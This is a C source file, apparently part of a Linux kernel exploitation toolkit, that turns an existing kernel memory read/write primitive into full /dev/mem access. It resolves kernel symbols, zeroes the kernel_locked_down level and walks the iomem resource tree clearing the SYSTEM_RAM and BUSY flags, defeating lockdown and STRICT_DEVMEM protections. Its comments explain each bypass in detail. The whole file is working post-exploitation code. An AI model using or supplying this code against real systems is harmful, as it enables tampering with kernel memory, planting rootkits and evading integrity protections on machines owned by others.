// SPDX-License-Identifier: GPL-2.0-only
/* /dev/mem as a kernel read/write primitive. See rw_devmem.h. */

#ifndef _GNU_SOURCE
#define _GNU_SOURCE
#endif

#include "rw_devmem.h"
#include "lmm_symbols.h"
#include "lmm_log.h"

#include <errno.h>
#include <fcntl.h>
#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

/* Two gates stand between a mapped module and /dev/mem, and both are data.
 *
 * The first is the lockdown level, a plain static in .bss rather than
 * __ro_after_init, so writing zero to it lifts every integrity restriction at
 * once. The second is CONFIG_STRICT_DEVMEM, which is compiled in and has no
 * runtime switch of its own - but devmem_is_allowed() reaches it only through
 * region_intersects(), and is_type_match() asks nothing more than whether the
 * resource's flags contain IORESOURCE_SYSTEM_RAM. struct resource keeps those
 * flags in ordinary writable data, so clearing the bit makes RAM look like
 * device memory and /dev/mem will serve it.
 *
 * IORESOURCE_BUSY has to go with them. A kernel built with
 * CONFIG_IO_STRICT_DEVMEM refuses /dev/mem for any busy resource outright,
 * without consulting the system-RAM bits at all, so on such a kernel clearing
 * SYSTEM_RAM alone leaves every address in RAM still refusing. Both bits are
 * saved and both are restored, so a kernel that has neither simply has one
 * bit restored to the value it already had. */
#define LMM_RESOURCE_START 0
#define LMM_RESOURCE_END 8
#define LMM_RESOURCE_FLAGS 24
#define LMM_RESOURCE_PARENT 40
#define LMM_RESOURCE_SIBLING 48
#define LMM_RESOURCE_CHILD 56
#define LMM_RESOURCE_MAX 256

/* Above any physical address a machine is likely to have, and above the
 * canonical kernel half of the address space, so a resource field that does
 * not satisfy it is a field the layout does not put there. */
#define LMM_PLAUSIBLE_PHYSICAL (1ULL << 52)

#define IORESOURCE_MEM 0x00000200
#define IORESOURCE_SYSRAM 0x01000000
#define IORESOURCE_BUSY 0x80000000
#define IORESOURCE_SYSTEM_RAM (IORESOURCE_MEM | IORESOURCE_SYSRAM)
#define IORESOURCE_UNBLOCK (IORESOURCE_SYSTEM_RAM | IORESOURCE_BUSY)

/* One resource whose flags were altered, with what they were beforehand.
 * The value is kept as a word rather than a uint32_t so that the structure
 * has no padding between the two fields: a uint32_t after a uint64_t would
 * sit at offset four, overlapping the low half of the address. */
struct saved_flags {
    uint64_t address;
    uint64_t flags;
};

struct lmm_devmem {
    int descriptor;
    /* A copy, not a pointer. The caller's struct lmm_rw is frequently a local
     * that has already gone out of scope by the time the changes are undone,
     * and the ops and state inside it outlive that: the operations are static
     * and the state belongs to the backend. */
    struct lmm_rw bootstrap;
    bool have_bootstrap;
    uint64_t level_address;
    uint32_t saved_level;
    bool have_level;
    struct saved_flags resources[LMM_RESOURCE_MAX];
    size_t resource_count;
    /* Addresses of siblings to return to, so a depth first walk needs no
     * recursion and no allocation. */
    struct saved_flags pending[LMM_RESOURCE_MAX];
    size_t pending_top;
};

static int read_word(struct lmm_rw *bootstrap, uint64_t address, uint32_t *value) {
    uint32_t word = 0;

    if (lmm_rw_read(bootstrap, address, &word, sizeof word)) return -EIO;
    *value = word;
    return 0;
}

static int write_word(struct lmm_rw *bootstrap, uint64_t address, uint32_t value) {
    if (lmm_rw_write(bootstrap, address, &value, sizeof value)) return -EIO;
    return 0;
}

/* Pointers in a resource, and its bounds, are 64 bit, so they cannot travel
 * through a word helper without losing their top half. */
static int read_pointer(struct lmm_rw *bootstrap, uint64_t address, uint64_t *value) {
    if (lmm_rw_read(bootstrap, address, value, sizeof *value)) return -EIO;
    return 0;
}

/* Lift the lockdown level. A kernel built without lockdown has no such symbol,
 * which is not a failure: /dev/mem is simply already permitted. */
static int unlock_lockdown(struct lmm_rw *bootstrap, struct lmm_devmem *device) {
    uint64_t address = 0;
    uint32_t level = 0;

    if (lmm_kallsyms_resolve(NULL, "kernel_locked_down", &address) || !address)
        return 0;
    if (read_word(bootstrap, address, &level)) return -EIO;

    device->level_address = address;
    device->saved_level = level;
    device->have_level = true;
    return write_word(bootstrap, address, 0);
}

/* Clear the System RAM indication from every resource that carries it.
 *
 * The whole tree has to be walked, not just the top level: the kernel image
 * is registered as a child of the System RAM resource, so "Kernel code",
 * "Kernel rodata", "Kernel data" and "Kernel bss" each describe a span of RAM
 * and each keeps devmem_is_allowed() refusing its own pages. Miss those and
 * /dev/mem opens but every write into the image comes back EPERM. */
/* The field offsets above are the only thing here that a different kernel
 * could get wrong, and getting them wrong would write into the wrong field of
 * a live data structure. So the layout is confirmed first: a child of the
 * root must point back at the root, and its own bounds must be sane. A kernel
 * that does not pass keeps using the vulnerable mapping instead. */
static int resource_layout_is_expected(struct lmm_rw *bootstrap, uint64_t root) {
    uint64_t child = 0, parent = 0;
    uint64_t child_start = 0, child_end = 0;

    if (read_pointer(bootstrap, root + LMM_RESOURCE_CHILD, &child)) return -1;
    /* The root's own child list is the only place a pointer can be hiding at
     * that offset, and a canonical kernel address is what it should hold. */
    if (!child || (child >> 48) != 0xffff) return -1;

    /* A child points back at its parent. That is the check that pins the
     * offsets down: no other field of a resource holds the root's address. */
    if (read_pointer(bootstrap, child + LMM_RESOURCE_PARENT, &parent)) return -1;
    if (parent != root) return -1;

    if (read_pointer(bootstrap, child + LMM_RESOURCE_START, &child_start)) return -1;
    if (read_pointer(bootstrap, child + LMM_RESOURCE_END, &child_end)) return -1;
    if (child_start > child_end) return -1;
    if (child_end >= LMM_PLAUSIBLE_PHYSICAL) return -1;
    return 0;
}

static int unlock_ram(struct lmm_rw *bootstrap, struct lmm_devmem *device) {
    uint64_t root = 0;
    uint64_t node = 0;

    if (lmm_kallsyms_resolve(NULL, "iomem_resource", &root) || !root) return 0;
    if (read_pointer(bootstrap, root + LMM_RESOURCE_CHILD, &node)) return -EIO;

    /* Failing here has to fail the whole unlock, not just this step: the
     * lockdown level is already lowered, and leaving it lowered while the
     * resources still refuse RAM would open /dev/mem and then refuse every
     * address in it. */
    if (resource_layout_is_expected(bootstrap, root)) {
        lmm_progress("the struct resource layout is not the one assumed");
        return -EINVAL;
    }
    lmm_progress("walking the resource tree from 0x%llx", (unsigned long long)root);
    /* Depth first: the sibling is set aside and the child taken next. A
     * sibling chain can loop back on its own head, so the work is bounded
     * rather than trusted to terminate. */
    while ((node || device->pending_top) &&
           device->resource_count + device->pending_top < 2 * LMM_RESOURCE_MAX) {
        /* Come back to a set-aside sibling once the branch below it ends. */
        if (!node) node = device->pending[--device->pending_top].address;
        uint64_t flags = 0;
        uint32_t word = 0;
        uint64_t sibling = 0;
        uint64_t child = 0;

        if (read_word(bootstrap, node + LMM_RESOURCE_FLAGS, &word)) return -EIO;
        flags = word;
        if ((flags & IORESOURCE_SYSTEM_RAM) == IORESOURCE_SYSTEM_RAM) {
            device->resources[device->resource_count].address =
                node + LMM_RESOURCE_FLAGS;
            device->resources[device->resource_count].flags = flags;
            device->resource_count++;
            lmm_progress("cleared 0x%llx from the resource at 0x%llx",
                         (unsigned long long)flags, (unsigned long long)node);
            if (write_word(bootstrap, node + LMM_RESOURCE_FLAGS,
                           (uint32_t)(flags & ~((uint64_t)IORESOURCE_UNBLOCK))))
                return -EIO;
        }
        if (read_pointer(bootstrap, node + LMM_RESOURCE_SIBLING, &sibling)) return -EIO;
        if (read_pointer(bootstrap, node + LMM_RESOURCE_CHILD, &child)) return -EIO;

        if (sibling && device->pending_top < LMM_RESOURCE_MAX)
            device->pending[device->pending_top++].address = sibling;
        node = child;
    }
    return 0;
}

int lmm_devmem_unlock(struct lmm_rw *bootstrap, struct lmm_devmem **out) {
    struct lmm_devmem *device;
    int descriptor;

    if (!bootstrap || !out) return -EINVAL;
    device = calloc(1, sizeof *device);
    if (!device) return -ENOMEM;
    device->descriptor = -1;
    /* Copied up front, not on success: a failure part way through has already
     * changed the lockdown level and some resources, and undoing those has to
     * travel the same primitive that made them. */
    device->bootstrap = *bootstrap;
    device->have_bootstrap = true;

    {
        int probe = unlock_lockdown(bootstrap, device);

        if (probe) {
            lmm_progress("lowering the lockdown level failed: %s", strerror(-probe));
            free(device);
            return probe;
        }
        lmm_note("lockdown level lowered");
    }
    {
        int probe = unlock_ram(bootstrap, device);

        if (probe) {
            lmm_devmem_close(device);
            return probe;
        }
    }

    /* Deliberately not O_SYNC: that asks PAT for an uncached mapping and the
     * kernel answers with a warning about the cache mode it gave instead. */
    descriptor = open("/dev/mem", O_RDWR | O_CLOEXEC);
    if (descriptor < 0) {
        int saved = errno;

        lmm_devmem_close(device);
        return saved ? -saved : -EIO;
    }
    device->descriptor = descriptor;
    lmm_note("/dev/mem opened for read and write (fd %d)", descriptor);
    lmm_note("unlock complete: %zu resource%s had SYSTEM_RAM and BUSY cleared",
             device->resource_count, device->resource_count == 1 ? "" : "s");
    *out = device;
    return 0;
}

/* One page at a time. The kernel's own loop refuses to cross into a page
 * whose alias is read-only, so a transfer that straddled one could not be
 * reported as partial without losing the rest. */
static int transfer(struct lmm_devmem *device, uint64_t physical, void *buffer,
                    size_t size, bool writing) {
    size_t done = 0;

    while (done < size) {
        size_t chunk = size - done;
        size_t to_page = 4096 - (physical & 4095);
        ssize_t count;

        if (chunk > to_page) chunk = to_page;
        if (writing)
            count = pwrite(device->descriptor, (char *)buffer + done, chunk,
                           (off_t)(physical + done));
        else
            count = pread(device->descriptor, (char *)buffer + done, chunk,
                          (off_t)(physical + done));
        if (count < 0) return -errno;
        if ((size_t)count != chunk) return -EIO;
        done += (size_t)count;
    }
    return 0;
}

int lmm_devmem_read(struct lmm_devmem *device, uint64_t physical,
                    void *destination, size_t size) {
    if (!device || device->descriptor < 0 || !destination) return -EINVAL;
    return transfer(device, physical, destination, size, false);
}

int lmm_devmem_write(struct lmm_devmem *device, uint64_t physical,
                     const void *source, size_t size) {
    if (!device || device->descriptor < 0 || !source) return -EINVAL;
    return transfer(device, physical, (void *)source, size, true);
}

void lmm_devmem_restore(struct lmm_devmem *device) {
    if (!device || !device->have_bootstrap) return;

    /* Both changes go back. The resource flags and the lockdown level are
     * consulted on every access rather than only at open, so leaving them in
     * place would keep /dev/mem working for anything that opens it later, and
     * would leave page_is_ram() answering no for ordinary memory. */
    for (size_t i = 0; i < device->resource_count; i++)
        write_word(&device->bootstrap, device->resources[i].address,
                   (uint32_t)device->resources[i].flags);
    if (device->have_level)
        write_word(&device->bootstrap, device->level_address, device->saved_level);
    device->have_bootstrap = false;
}

void lmm_devmem_release(struct lmm_devmem *device) {
    if (!device) return;
    if (device->descriptor >= 0) close(device->descriptor);
    free(device);
}

void lmm_devmem_close(struct lmm_devmem *device) {
    lmm_devmem_restore(device);
    lmm_devmem_release(device);
}
